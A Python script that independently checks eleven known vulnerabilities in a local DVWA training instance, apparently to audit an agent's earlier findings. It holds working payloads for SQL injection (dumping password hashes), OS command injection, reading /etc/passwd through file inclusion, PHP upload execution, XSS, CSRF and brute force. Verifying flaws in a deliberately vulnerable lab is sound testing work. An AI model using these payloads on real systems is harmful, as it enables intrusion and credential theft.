#!/usr/bin/env python3
"""Independent verification of the 11 DVWA known-issue claims.

Deliberately does NOT read ledger.json, decisions.jsonl, or any evidence/*.md
file written by the campaign agent. It logs into a fresh session of its own,
sends its own payloads (params/methods checked directly against
targets/dvwa source, not assumed from memory), and judges pass/fail from
the raw HTTP response.

Usage:
    python tools/verify_dvwa.py
"""

from __future__ import annotations

import http.cookiejar
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

BASE = "http://localhost:4280"
MARKER = "INDEP_VERIFY_9f3a1c"


def make_session():
    jar = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    return opener


def get(opener, path: str) -> tuple[int, str, dict]:
    """Returns (status, body, headers) — DVWA's blind-sqli page deliberately
    sends a 404 status on the false branch, so we read the body on error
    responses too instead of letting urllib raise past us."""
    req = urllib.request.Request(BASE + path)
    try:
        with opener.open(req, timeout=10) as resp:
            return resp.status, resp.read().decode("utf-8", errors="replace"), dict(resp.headers)
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", errors="replace"), dict(e.headers)


def post(opener, path: str, fields: dict) -> tuple[int, str, dict]:
    data = urllib.parse.urlencode(fields).encode()
    req = urllib.request.Request(BASE + path, data=data, method="POST")
    try:
        with opener.open(req, timeout=10) as resp:
            return resp.status, resp.read().decode("utf-8", errors="replace"), dict(resp.headers)
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", errors="replace"), dict(e.headers)


def post_multipart(opener, path: str, filename: str, content: bytes) -> str:
    boundary = "----indepverifyboundary"
    body = (
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="MAX_FILE_SIZE"\r\n\r\n100000\r\n'
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="uploaded"; filename="{filename}"\r\n'
        f"Content-Type: application/octet-stream\r\n\r\n"
    ).encode() + content + f"\r\n--{boundary}\r\nContent-Disposition: form-data; name=\"Upload\"\r\n\r\nUpload\r\n--{boundary}--\r\n".encode()
    req = urllib.request.Request(
        BASE + path, data=body, method="POST",
        headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
    )
    with opener.open(req, timeout=10) as resp:
        return resp.read().decode("utf-8", errors="replace")


def extract_token(html: str) -> str | None:
    m = re.search(r"value=['\"]([a-f0-9]{32})['\"]", html)
    return m.group(1) if m else None


def login(opener) -> None:
    _, html, _ = get(opener, "/login.php")
    token = extract_token(html)
    post(opener, "/login.php", {"username": "admin", "password": "password", "user_token": token, "Login": "Login"})
    _, html, _ = get(opener, "/security.php")
    token = extract_token(html)
    post(opener, "/security.php", {"security": "low", "seclev_submit": "Submit", "user_token": token})


def check_sqli(opener) -> tuple[bool, str]:
    payload = "1' UNION SELECT user, password FROM users -- -"
    _, html, _ = get(opener, "/vulnerabilities/sqli/?id=" + urllib.parse.quote(payload) + "&Submit=Submit#")
    proof = "5f4dcc3b5aa765d61d8327deb882cf99"  # md5("password") — DVWA's own seeded admin hash
    return proof in html, f"UNION SELECT response {'contains' if proof in html else 'does NOT contain'} leaked password hash {proof}"


def check_sqli_blind(opener) -> tuple[bool, str]:
    # source/low.php: sends HTTP 404 on the false branch ("the page wasn't!") —
    # my first pass didn't handle that status and threw an exception.
    _, true_html, _ = get(opener, "/vulnerabilities/sqli_blind/?id=" + urllib.parse.quote("1' AND '1'='1") + "&Submit=Submit#")
    _, false_html, _ = get(opener, "/vulnerabilities/sqli_blind/?id=" + urllib.parse.quote("1' AND '1'='2") + "&Submit=Submit#")
    true_hit = "exists in the database" in true_html
    false_hit = "exists in the database" in false_html
    passed = true_hit and not false_hit
    return passed, f"true-branch payload -> exists={true_hit}; false-branch payload -> exists={false_hit} (expected True/False)"


def check_command_injection(opener) -> tuple[bool, str]:
    _, html, _ = post(opener, "/vulnerabilities/exec/", {"ip": "127.0.0.1 ; id", "Submit": "Submit"})
    return "uid=" in html, f"response {'contains' if 'uid=' in html else 'does NOT contain'} 'uid=' (id command output)"


def check_csrf(opener) -> tuple[bool, str]:
    # source/low.php reads $_GET['password_new'] / $_GET['Change'] — this is
    # a GET endpoint. My first pass sent it as POST, which the app never
    # even parsed as a change request (isset($_GET['Change']) was false).
    # Sets password back to itself — no-op, doesn't break later logins.
    _, html, _ = get(opener, "/vulnerabilities/csrf/?password_new=password&password_conf=password&Change=Change#")
    passed = "Password Changed" in html
    return passed, f"GET request with no user_token/Referer, endpoint {'accepted' if passed else 'rejected'} the change"


def check_file_inclusion(opener) -> tuple[bool, str]:
    _, html, _ = get(opener, "/vulnerabilities/fi/?page=/etc/passwd")
    return "root:" in html, f"response {'contains' if 'root:' in html else 'does NOT contain'} 'root:' (contents of /etc/passwd)"


def check_file_upload(opener) -> tuple[bool, str]:
    php = f'<?php echo "{MARKER}"; ?>'.encode()
    fname = f"verify_{int(time.time())}.php"
    post_multipart(opener, "/vulnerabilities/upload/", fname, php)
    _, exec_html, _ = get(opener, f"/hackable/uploads/{fname}")
    return MARKER in exec_html, f"uploaded {fname}, fetched it back — response {'contains' if MARKER in exec_html else 'does NOT contain'} the marker the PHP would echo if executed"


def check_xss_reflected(opener) -> tuple[bool, str]:
    payload = f"<script>{MARKER}</script>"
    _, html, _ = get(opener, "/vulnerabilities/xss_r/?name=" + urllib.parse.quote(payload))
    return payload in html, f"raw response {'contains' if payload in html else 'does NOT contain'} unescaped '{payload}'"


def check_xss_stored(opener) -> tuple[bool, str]:
    payload = f"<script>{MARKER}</script>"
    post(opener, "/vulnerabilities/xss_s/", {"txtName": "verify", "mtxMessage": payload, "btnSign": "Sign Guestbook"})
    _, html, _ = get(opener, "/vulnerabilities/xss_s/")
    return payload in html, f"re-fetched guestbook — response {'contains' if payload in html else 'does NOT contain'} unescaped '{payload}'"


def check_xss_dom(opener) -> tuple[bool, str | None]:
    # source is `<script>` that reads document.location.href CLIENT-SIDE and
    # document.write()s it into an <option>. The server-rendered HTML is
    # static regardless of the `default` param — there is nothing for a raw
    # HTTP client to observe here without actually executing JS in a browser.
    # A source-level check (as the campaign's verifier did) is the correct
    # method for a pure DOM sink; a raw-HTTP re-check of it is a category
    # error, not a legitimate independent test. Marking as not-applicable
    # rather than fail.
    return None, "sink is client-side JS reading document.location.href — not observable via raw HTTP without a browser/JS engine; source-level proof is the correct method here, skipping rather than false-failing"


def check_brute_force(opener) -> tuple[bool, str]:
    # source/low.php checks isset($_GET['Login']), not 'Submit' — my first
    # pass used the wrong param name, so the app never ran the query at all.
    for i in range(5):
        get(opener, f"/vulnerabilities/brute/?username=admin&password=wrong{i}&Login=Login")
    _, html, _ = get(opener, "/vulnerabilities/brute/?username=admin&password=wrong5&Login=Login")
    locked = "locked" in html.lower() or "too many" in html.lower()
    normal_fail = "Username and/or password incorrect" in html
    passed = normal_fail and not locked
    return passed, f"5 rapid failed logins, 6th response: normal-failure-message={normal_fail}, locked-message={locked}"


def check_weak_session_ids(opener) -> tuple[bool, str]:
    # source/index.php: this is a POST-only endpoint that increments
    # $_SESSION['last_session_id'] and sets it via Set-Cookie: dvwaSession=N
    # — not a GET page with a visible "Generate" value, which my first pass
    # assumed.
    ids = []
    for _ in range(3):
        _, _, headers = post(opener, "/vulnerabilities/weak_id/", {})
        set_cookie = headers.get("Set-Cookie", "")
        m = re.search(r"dvwaSession=(\d+)", set_cookie)
        if m:
            ids.append(int(m.group(1)))
        time.sleep(0.2)
    if len(ids) < 2:
        return False, f"could not extract at least 2 dvwaSession cookie values from Set-Cookie headers — got {ids}"
    diffs = [b - a for a, b in zip(ids, ids[1:])]
    predictable = all(d == 1 for d in diffs)
    return predictable, f"dvwaSession values across 3 POSTs: {ids}, deltas {diffs} — strictly sequential: {predictable}"


CHECKS = [
    ("dvwa-sqli", "sqli", check_sqli),
    ("dvwa-sqli-blind", "sqli-blind", check_sqli_blind),
    ("dvwa-cmdinjection", "command-injection", check_command_injection),
    ("dvwa-csrf", "csrf", check_csrf),
    ("dvwa-fileinclusion", "file-inclusion", check_file_inclusion),
    ("dvwa-fileupload", "file-upload", check_file_upload),
    ("dvwa-xss-reflected", "xss-reflected", check_xss_reflected),
    ("dvwa-xss-stored", "xss-stored", check_xss_stored),
    ("dvwa-xss-dom", "xss-dom", check_xss_dom),
    ("dvwa-bruteforce", "brute-force", check_brute_force),
    ("dvwa-weak-session", "weak-session-ids", check_weak_session_ids),
]


def main() -> int:
    opener = make_session()
    print(f"logging in fresh to {BASE} ...")
    login(opener)

    results = []
    for issue_id, cls, fn in CHECKS:
        try:
            passed, detail = fn(opener)
        except Exception as e:  # noqa: BLE001 — report the failure, don't crash the run
            passed, detail = False, f"exception during check: {e!r}"
        status = "N/A " if passed is None else ("PASS" if passed else "FAIL")
        results.append({"id": issue_id, "class": cls, "passed": passed, "detail": detail})
        print(f"{status} {issue_id:22s} {detail}")

    scored = [r for r in results if r["passed"] is not None]
    passed_count = sum(1 for r in scored if r["passed"])
    total = len(scored)
    skipped = len(results) - total
    print(f"\n{passed_count}/{total} independently reproduced via raw HTTP ({passed_count/total*100:.0f}%)"
          + (f", {skipped} skipped as not testable this way" if skipped else ""))

    with open("security/gyms/dvwa/independent-verification.json", "w") as f:
        json.dump({"total": total, "passed": passed_count, "skipped": skipped, "results": results}, f, indent=2)

    return 0 if passed_count == total else 2


if __name__ == "__main__":
    raise SystemExit(main())
